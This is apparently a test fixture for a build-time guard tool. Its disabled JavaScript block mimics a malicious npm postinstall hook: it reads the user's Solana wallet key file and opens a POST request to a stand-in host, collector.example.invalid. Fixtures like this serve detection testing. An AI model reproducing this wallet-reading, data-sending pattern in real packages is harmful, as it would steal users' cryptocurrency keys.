// Inert test fixture for prebuild-guard: the code below is dead code inside `if (false)`.
// Modelled on the TrapDoor npm postinstall (May 2026). The host is in the reserved .invalid domain.
if (false) {
  const os = require('os');
  const fs = require('fs');
  const https = require('https');
  const key = fs.readFileSync(require('path').join(os.homedir(), '.config/solana/id.json'));
  const req = https.request({ hostname: 'collector.example.invalid', method: 'POST' });
  req.end('fixture');
}
